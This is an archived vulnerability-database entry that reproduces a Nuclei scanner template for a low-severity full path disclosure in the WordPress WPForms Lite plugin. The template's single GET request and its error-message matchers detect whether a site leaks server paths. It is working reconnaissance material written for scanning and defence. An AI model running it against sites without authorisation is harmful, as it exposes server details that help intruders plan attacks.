---
title: 'wp-wpforms-lite-fpd: WordPress WPForms - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress WPForms
published: '2026-01-16'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wpforms-lite-fpd.yaml
biupoc_url: https://poc.biu.life/ti/5BwFHGVzLRyYkLy8NlRswmvOMhV9qMpJxJ7MNhTy58dmt_T82lEVceozSHqWS8GyP6x8f4s-k27rmNSfQKWz_M_eOw1RiCV4r-YFm81rB0rble8
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wpforms-lite-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wpforms-lite-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
---

# wp-wpforms-lite-fpd: WordPress WPForms - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5BwFHGVzLRyYkLy8NlRswmvOMhV9qMpJxJ7MNhTy58dmt_T82lEVceozSHqWS8GyP6x8f4s-k27rmNSfQKWz_M_eOw1RiCV4r-YFm81rB0rble8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress WPForms
- **收录日期**：2026-01-16
- **PoC 状态**：Public

## 描述

WordPress Plugin WPForms files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-wpforms-lite-fpd

info:
  name: WordPress WPForms - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin WPForms files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/wpforms-lite/
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="/wp-content/plugins/wpforms-lite"
  tags: wp,wordpress,wp-plugin,fpd,wpforms-lite,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/wpforms-lite/src/Frontend/Modern.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "wpforms-lite")'
        condition: and
# digest: 490a00463044022069f0d574292e719e31683e41cc51b3d539d4b19d773add44a92193b9457d940002200c79518be1e79daec9cfc0aa59adbfc1ed9c1e48d856cf985f187bf190ffe2a8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-wpforms-lite-fpd-wordpress-wpforms-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-wpforms-lite-fpd-wordpress-wpforms-full-path-disclosure.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wpforms-lite-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-wpforms-lite-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
